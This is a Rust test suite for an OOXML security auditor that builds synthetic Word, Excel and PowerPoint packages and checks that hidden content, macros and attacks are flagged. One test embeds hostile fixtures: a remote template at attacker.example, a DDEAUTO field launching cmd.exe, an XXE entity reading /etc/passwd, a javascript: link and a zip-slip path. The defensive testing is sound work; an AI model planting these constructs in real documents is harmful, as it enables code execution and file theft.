// SPDX-License-Identifier: MIT OR Apache-2.0

//! Synthetic test suite for `sorane-ooxml` Phase 1 (ADR-003):
//! OPC reader, OOXML security/review auditor, DOCX/XLSX/PPTX inspector, and Mode A RenderEnvelope.

use miniz_oxide::deflate::compress_to_vec;
use sorane_ooxml::{
    OoxmlAuditOptions, OoxmlAuditReport, OoxmlError, OoxmlFindingCode, OoxmlInspectOptions,
    OoxmlInspection, OoxmlKind, OpcLimits, RenderEnvelope, RenderOutputFormat, RenderTrustState,
    audit_ooxml, audit_ooxml_with_options, build_render_envelope, canonical_options_sha256,
    inspect_ooxml, inspect_ooxml_with_options, is_cfb_encrypted_ooxml, is_ooxml_bytes,
    verify_render_envelope_deterministic,
};

fn crc32(bytes: &[u8]) -> u32 {
    let mut crc: u32 = 0xFFFF_FFFF;
    for &b in bytes {
        crc ^= u32::from(b);
        for _ in 0..8 {
            if (crc & 1) != 0 {
                crc = (crc >> 1) ^ 0xEDB8_8320;
            } else {
                crc >>= 1;
            }
        }
    }
    !crc
}

fn build_zip(entries: &[(&str, &[u8], bool)]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();

    for &(name, data, deflate) in entries {
        let local_offset = out.len() as u32;
        let name_bytes = name.as_bytes();
        let checksum = crc32(data);
        let (method, payload): (u16, Vec<u8>) = if deflate {
            (8, compress_to_vec(data, 6))
        } else {
            (0, data.to_vec())
        };
        let comp_len = payload.len() as u32;
        let uncomp_len = data.len() as u32;

        // Local File Header
        out.extend_from_slice(&[0x50, 0x4B, 0x03, 0x04]);
        out.extend_from_slice(&20u16.to_le_bytes()); // version needed
        out.extend_from_slice(&0x0800u16.to_le_bytes()); // UTF-8 flag
        out.extend_from_slice(&method.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes()); // mod time
        out.extend_from_slice(&0u16.to_le_bytes()); // mod date
        out.extend_from_slice(&checksum.to_le_bytes());
        out.extend_from_slice(&comp_len.to_le_bytes());
        out.extend_from_slice(&uncomp_len.to_le_bytes());
        out.extend_from_slice(&(name_bytes.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes()); // extra len
        out.extend_from_slice(name_bytes);
        out.extend_from_slice(&payload);

        // Central Directory Header
        central.extend_from_slice(&[0x50, 0x4B, 0x01, 0x02]);
        central.extend_from_slice(&20u16.to_le_bytes()); // version made by
        central.extend_from_slice(&20u16.to_le_bytes()); // version needed
        central.extend_from_slice(&0x0800u16.to_le_bytes()); // UTF-8 flag
        central.extend_from_slice(&method.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&checksum.to_le_bytes());
        central.extend_from_slice(&comp_len.to_le_bytes());
        central.extend_from_slice(&uncomp_len.to_le_bytes());
        central.extend_from_slice(&(name_bytes.len() as u16).to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes()); // extra len
        central.extend_from_slice(&0u16.to_le_bytes()); // comment len
        central.extend_from_slice(&0u16.to_le_bytes()); // disk start
        central.extend_from_slice(&0u16.to_le_bytes()); // internal attrs
        central.extend_from_slice(&0u32.to_le_bytes()); // external attrs
        central.extend_from_slice(&local_offset.to_le_bytes());
        central.extend_from_slice(name_bytes);
    }

    let cd_offset = out.len() as u32;
    let cd_size = central.len() as u32;
    out.extend_from_slice(&central);

    // End of Central Directory
    let count = entries.len() as u16;
    out.extend_from_slice(&[0x50, 0x4B, 0x05, 0x06]);
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&count.to_le_bytes());
    out.extend_from_slice(&count.to_le_bytes());
    out.extend_from_slice(&cd_size.to_le_bytes());
    out.extend_from_slice(&cd_offset.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

fn minimal_docx(extra_parts: &[(&str, &[u8])]) -> Vec<u8> {
    let ct = br#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Default Extension="png" ContentType="image/png"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>"#;
    let root_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>"#;
    let core = r#"<?xml version="1.0" encoding="UTF-8"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/">
  <dc:title>補助金交付申請書（添付別紙）</dc:title>
  <dc:creator>申請太郎</dc:creator>
</cp:coreProperties>"#
        .as_bytes();
    let doc = r#"<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:pPr><w:pStyle w:val="Heading1"/></w:pPr><w:r><w:t>1. 事業概要</w:t></w:r></w:p>
    <w:p><w:r><w:t>デジタル申請の添付資料テストです。</w:t></w:r></w:p>
    <w:tbl><w:tr><w:tc><w:p><w:r><w:t>項目A</w:t></w:r></w:p></w:tc></w:tr></w:tbl>
  </w:body>
</w:document>"#
        .as_bytes();
    let doc_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://sorane.dev" TargetMode="External"/>
</Relationships>"#;
    let png_sig: &[u8] = &[0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 0];

    let mut entries: Vec<(&str, &[u8], bool)> = vec![
        ("[Content_Types].xml", ct, true),
        ("_rels/.rels", root_rels, true),
        ("docProps/core.xml", core, true),
        ("word/document.xml", doc, true),
        ("word/_rels/document.xml.rels", doc_rels, true),
        ("word/media/image1.png", png_sig, false),
    ];
    for &(path, bytes) in extra_parts {
        entries.push((path, bytes, true));
    }
    build_zip(&entries)
}

#[test]
fn types_are_send_and_sync() {
    fn assert_send_sync<T: Send + Sync>() {}
    assert_send_sync::<OoxmlAuditReport>();
    assert_send_sync::<OoxmlInspection>();
    assert_send_sync::<RenderEnvelope>();
    assert_send_sync::<OoxmlError>();
}

#[test]
fn clean_docx_passes_audit_and_extracts_structure() {
    let bytes = minimal_docx(&[]);
    assert!(is_ooxml_bytes(&bytes));

    let mut audit_opts = OoxmlAuditOptions::default();
    audit_opts.filename = Some("application.docx".into());
    let report = audit_ooxml_with_options(&bytes, &audit_opts);
    assert!(report.safe, "findings: {:?}", report.findings);
    assert_eq!(report.kind, Some(OoxmlKind::Docx));
    assert!(!report.has_macros);
    assert!(!report.has_external_active_refs);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.code == OoxmlFindingCode::ExternalHyperlink)
    );

    let inspected = inspect_ooxml(&bytes).expect("inspect clean docx");
    assert_eq!(inspected.kind, OoxmlKind::Docx);
    assert_eq!(
        inspected.core_properties.title.as_deref(),
        Some("補助金交付申請書（添付別紙）")
    );
    assert_eq!(inspected.table_count, 1);
    assert_eq!(inspected.paragraphs.len(), 3);
    assert_eq!(
        inspected.paragraphs[0].style_id.as_deref(),
        Some("Heading1")
    );
    assert_eq!(inspected.media_assets.len(), 1);
    assert_eq!(inspected.media_assets[0].sniffed_mime, "image/png");
    assert!(inspected.media_assets[0].is_safe_web_image);
    assert!(
        inspected
            .extracted_text
            .contains("デジタル申請の添付資料テストです。")
    );
}

#[test]
fn xlsx_handles_empty_cell_bomb_hidden_sheet_and_uncached_formula() {
    let ct = br#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>
</Types>"#;
    let root_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>
</Relationships>"#;
    let wb = r#"<?xml version="1.0" encoding="UTF-8"?>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <sheets>
    <sheet name="経費明細" sheetId="1" r:id="rId1"/>
    <sheet name="非表示メモ" sheetId="2" state="hidden" r:id="rId2"/>
  </sheets>
</workbook>"#
        .as_bytes();
    let wb_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet2.xml"/>
</Relationships>"#;
    let sst = r#"<?xml version="1.0" encoding="UTF-8"?>
<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="2" uniqueCount="2">
  <si><t>費目</t></si>
  <si><t>クラウド利用料</t></si>
</sst>"#
        .as_bytes();
    let sheet1 = r#"<?xml version="1.0" encoding="UTF-8"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <cols><col min="4" max="4" hidden="1"/></cols>
  <sheetData>
    <row r="1">
      <c r="A1" t="s"><v>0</v></c>
      <c r="B1"><v>金額</v></c>
      <c r="C1" s="5"/>
    </row>
    <row r="2" hidden="1">
      <c r="A2" t="s"><v>1</v></c>
      <c r="B2"><f>SUM(B1:B1)</f></c>
    </row>
    <row r="1048576">
      <c r="XFD1048576" s="9"/>
    </row>
  </sheetData>
</worksheet>"#
        .as_bytes();
    let sheet2 = r#"<?xml version="1.0" encoding="UTF-8"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>内部メモ</t></is></c></row></sheetData>
</worksheet>"#
        .as_bytes();

    let bytes = build_zip(&[
        ("[Content_Types].xml", ct, true),
        ("_rels/.rels", root_rels, true),
        ("xl/workbook.xml", wb, true),
        ("xl/_rels/workbook.xml.rels", wb_rels, true),
        ("xl/sharedStrings.xml", sst, true),
        ("xl/worksheets/sheet1.xml", sheet1, true),
        ("xl/worksheets/sheet2.xml", sheet2, true),
    ]);

    let audit = audit_ooxml(&bytes);
    assert!(audit.safe);
    assert!(audit.has_hidden_content);
    assert!(
        audit
            .findings
            .iter()
            .any(|f| f.code == OoxmlFindingCode::HiddenSheetPresent)
    );
    assert!(
        audit
            .findings
            .iter()
            .any(|f| f.code == OoxmlFindingCode::HiddenRowsOrColumns)
    );

    let inspected = inspect_ooxml(&bytes).expect("inspect xlsx");
    assert_eq!(inspected.kind, OoxmlKind::Xlsx);
    assert_eq!(inspected.sheets.len(), 2);
    let s1 = &inspected.sheets[0];
    assert_eq!(s1.name, "経費明細");
    assert_eq!(s1.used_rows, 2); // row 1048576 empty styled cell was ignored!
    assert_eq!(s1.used_cols, 2);
    assert_eq!(s1.hidden_rows, 1);
    assert_eq!(s1.hidden_cols, 1);
    assert_eq!(s1.uncached_formula_count, 1);
    assert!(
        inspected
            .unrendered_objects
            .iter()
            .any(|u| u.kind == "uncached_formula")
    );
    assert!(inspected.extracted_text.contains("クラウド利用料"));
}

#[test]
fn pptx_extracts_slides_hidden_flag_and_notes() {
    let ct = br#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/ppt/presentation.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml"/>
</Types>"#;
    let root_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="ppt/presentation.xml"/>
</Relationships>"#;
    let pres = br#"<?xml version="1.0" encoding="UTF-8"?>
<p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <p:sldIdLst><p:sldId id="256" r:id="rId1"/></p:sldIdLst>
</p:presentation>"#;
    let pres_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/slide" Target="slides/slide1.xml"/>
</Relationships>"#;
    let slide1 = r#"<?xml version="1.0" encoding="UTF-8"?>
<p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" show="0">
  <p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>事業計画スライド</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld>
</p:sld>"#
        .as_bytes();
    let slide1_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/notesSlide" Target="../notesSlides/notesSlide1.xml"/>
</Relationships>"#;
    let notes1 = r#"<?xml version="1.0" encoding="UTF-8"?>
<p:notes xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">
  <p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>審査員向け補足メモ</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld>
</p:notes>"#
        .as_bytes();

    let bytes = build_zip(&[
        ("[Content_Types].xml", ct, true),
        ("_rels/.rels", root_rels, true),
        ("ppt/presentation.xml", pres, true),
        ("ppt/_rels/presentation.xml.rels", pres_rels, true),
        ("ppt/slides/slide1.xml", slide1, true),
        ("ppt/slides/_rels/slide1.xml.rels", slide1_rels, true),
        ("ppt/notesSlides/notesSlide1.xml", notes1, true),
    ]);

    let audit = audit_ooxml(&bytes);
    assert!(audit.safe);
    assert!(audit.has_hidden_content);
    assert!(
        audit
            .findings
            .iter()
            .any(|f| f.code == OoxmlFindingCode::HiddenSlidePresent)
    );

    let inspected = inspect_ooxml(&bytes).expect("inspect pptx");
    assert_eq!(inspected.kind, OoxmlKind::Pptx);
    assert_eq!(inspected.slides.len(), 1);
    assert!(inspected.slides[0].hidden);
    assert_eq!(
        inspected.slides[0].title.as_deref(),
        Some("事業計画スライド")
    );
    assert_eq!(
        inspected.slides[0].notes_text.as_deref(),
        Some("審査員向け補足メモ")
    );
}

#[test]
fn detects_encrypted_cfb_ooxml_and_legacy_binary_cfb() {
    let mut encrypted = vec![0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
    encrypted.extend_from_slice(&[0u8; 64]);
    encrypted.extend_from_slice(b"E\0n\0c\0r\0y\0p\0t\0e\0d\0P\0a\0c\0k\0a\0g\0e\0");

    assert!(is_cfb_encrypted_ooxml(&encrypted));
    assert!(is_ooxml_bytes(&encrypted));

    let report = audit_ooxml(&encrypted);
    assert!(!report.safe);
    assert!(report.is_encrypted);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.code == OoxmlFindingCode::EncryptedOoxml)
    );
    assert!(matches!(
        inspect_ooxml(&encrypted),
        Err(OoxmlError::EncryptedPackage(_))
    ));

    let mut legacy_doc = vec![0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
    legacy_doc.extend_from_slice(&[0u8; 128]);
    assert!(!is_cfb_encrypted_ooxml(&legacy_doc));
    assert!(matches!(
        inspect_ooxml(&legacy_doc),
        Err(OoxmlError::Unsupported(_))
    ));
}

#[test]
fn detects_macros_external_template_dde_ole_xxe_emf_and_track_changes() {
    let malicious_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://attacker.example/evil.dotm" TargetMode="External"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="javascript:alert(1)" TargetMode="External"/>
</Relationships>"#;
    let dde_header = r#"<?xml version="1.0" encoding="UTF-8"?>
<w:hdr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:p>
    <w:r><w:instrText>DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc"</w:instrText></w:r>
    <w:ins w:id="1" w:author="reviewer"><w:r><w:t>修正追記</w:t></w:r></w:ins>
  </w:p>
</w:hdr>"#
        .as_bytes();
    let comments = r#"<?xml version="1.0" encoding="UTF-8"?>
<w:comments xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:comment w:id="0"><w:p><w:r><w:t>要確認</w:t></w:r></w:p></w:comment>
</w:comments>"#
        .as_bytes();
    let xxe_part = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<root>&xxe;</root>"#;
    let mut emf = vec![0u8; 48];
    emf[0] = 0x01;
    emf[40..44].copy_from_slice(b" EMF");

    let bytes = minimal_docx(&[
        ("word/vbaProject.bin", b"FAKE_VBA"),
        ("word/embeddings/oleObject1.bin", b"FAKE_OLE"),
        ("word/_rels/settings.xml.rels", malicious_rels),
        ("word/header1.xml", dde_header),
        ("word/comments.xml", comments),
        ("word/customXml/item1.xml", xxe_part),
        ("word/media/diagram1.emf", &emf),
    ]);

    let mut audit_opts = OoxmlAuditOptions::default();
    audit_opts.filename = Some("innocent.docx".into());
    let report = audit_ooxml_with_options(&bytes, &audit_opts);
    assert!(!report.safe);
    assert!(report.has_macros);
    assert!(report.has_external_active_refs);
    assert!(report.has_dde);
    assert!(report.has_ole_or_activex);
    assert!(report.has_track_changes);
    assert!(report.has_comments);
    assert!(report.has_legacy_metafiles);

    for expected in [
        OoxmlFindingCode::VbaMacroPresent,
        OoxmlFindingCode::ExternalActiveRelationship,
        OoxmlFindingCode::DdeField,
        OoxmlFindingCode::EmbeddedOleObject,
        OoxmlFindingCode::XmlSecurityRisk,
        OoxmlFindingCode::TrackChangesPresent,
        OoxmlFindingCode::CommentsPresent,
        OoxmlFindingCode::LegacyMetafilePresent,
        OoxmlFindingCode::ExtensionMismatch,
    ] {
        assert!(
            report.findings.iter().any(|f| f.code == expected),
            "missing expected finding {expected:?} in {:?}",
            report.findings
        );
    }

    let inspected = inspect_ooxml(&bytes).expect("inspect still extracts safe document parts");
    assert!(inspected.unrendered_objects.iter().any(|u| u.kind == "emf"));
    assert!(inspected.unrendered_objects.iter().any(|u| u.kind == "ole"));
}

#[test]
fn detects_zip_slip_and_duplicate_case_insensitive_entries() {
    let zip_slip = build_zip(&[("../escape.xml", b"<x/>", false)]);
    let rep = audit_ooxml(&zip_slip);
    assert!(!rep.safe);
    assert!(
        rep.findings
            .iter()
            .any(|f| f.code == OoxmlFindingCode::ZipSecurityRisk)
    );

    let ct = br#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>"#;
    let shadowed = build_zip(&[
        ("[Content_Types].xml", ct, false),
        ("word/document.xml", b"<w:document/>", false),
        ("WORD/DOCUMENT.XML", b"<w:document/>", false),
    ]);
    let rep_dup = audit_ooxml(&shadowed);
    assert!(!rep_dup.safe);
    assert!(
        rep_dup
            .findings
            .iter()
            .any(|f| f.code == OoxmlFindingCode::ZipSecurityRisk && f.message.contains("duplicate"))
    );
}

#[test]
fn mode_a_render_envelope_verifies_deterministic_and_catches_spoofing() {
    let original = minimal_docx(&[]);
    let audit = audit_ooxml(&original);
    let opts = OoxmlInspectOptions::default();
    let opts_sha = canonical_options_sha256(&opts).expect("options sha256");

    let render_ir = |bytes: &[u8]| -> Result<Vec<u8>, OoxmlError> {
        let inspected = inspect_ooxml_with_options(bytes, &opts)?;
        serde_json::to_vec(&inspected).map_err(|e| OoxmlError::InvalidPackage(e.to_string()))
    };

    let client_output = render_ir(&original).expect("client render");
    let envelope = build_render_envelope(
        &original,
        OoxmlKind::Docx,
        opts_sha.clone(),
        RenderOutputFormat::IrJson,
        &client_output,
        true,
        RenderTrustState::ClientSupplied,
        &audit,
        Vec::new(),
    );

    // 1. Honest submission -> ServerVerified
    let ok = verify_render_envelope_deterministic(&original, &envelope, &client_output, render_ir)
        .expect("verify honest");
    assert!(ok.input_sha256_matches);
    assert!(ok.output_sha256_matches);
    assert!(ok.recomputed_output_matches);
    assert_eq!(ok.resulting_trust_state, RenderTrustState::ServerVerified);

    // 2. Split-view spoofing: client forged BOTH envelope.output.sha256 and supplied_output
    let spoofed_output = br#"{"fake":"clean_document"}"#;
    let spoofed_envelope = build_render_envelope(
        &original,
        OoxmlKind::Docx,
        opts_sha.clone(),
        RenderOutputFormat::IrJson,
        spoofed_output,
        true,
        RenderTrustState::ClientSupplied,
        &audit,
        Vec::new(),
    );
    let spoof_res = verify_render_envelope_deterministic(
        &original,
        &spoofed_envelope,
        spoofed_output,
        render_ir,
    )
    .expect("verify spoofed");
    assert!(spoof_res.input_sha256_matches);
    assert!(spoof_res.output_sha256_matches);
    assert!(!spoof_res.recomputed_output_matches);
    assert_eq!(
        spoof_res.resulting_trust_state,
        RenderTrustState::VerificationMismatch
    );

    // 3. Non-deterministic output (e.g. browser Canvas PNG) is NEVER promoted to ServerVerified
    let png_thumb = b"\x89PNG\r\n\x1a\nTHUMB";
    let nondet_env = build_render_envelope(
        &original,
        OoxmlKind::Docx,
        opts_sha,
        RenderOutputFormat::ThumbnailPng,
        png_thumb,
        false,
        RenderTrustState::ClientSupplied,
        &audit,
        Vec::new(),
    );
    let nondet_res =
        verify_render_envelope_deterministic(&original, &nondet_env, png_thumb, render_ir)
            .expect("verify non-det");
    assert_eq!(
        nondet_res.resulting_trust_state,
        RenderTrustState::ClientSupplied
    );
    assert!(!nondet_res.recomputed_output_matches);

    // 4. Size limit guard
    let mut tiny_limits = OpcLimits::default();
    tiny_limits.max_entry_bytes = 16;
    let mut tiny_opts = OoxmlAuditOptions::default();
    tiny_opts.limits = tiny_limits;
    let rep_tiny = audit_ooxml_with_options(&original, &tiny_opts);
    assert!(!rep_tiny.safe);
    assert!(
        rep_tiny
            .findings
            .iter()
            .any(|f| f.code == OoxmlFindingCode::SizeLimitExceeded)
    );
}
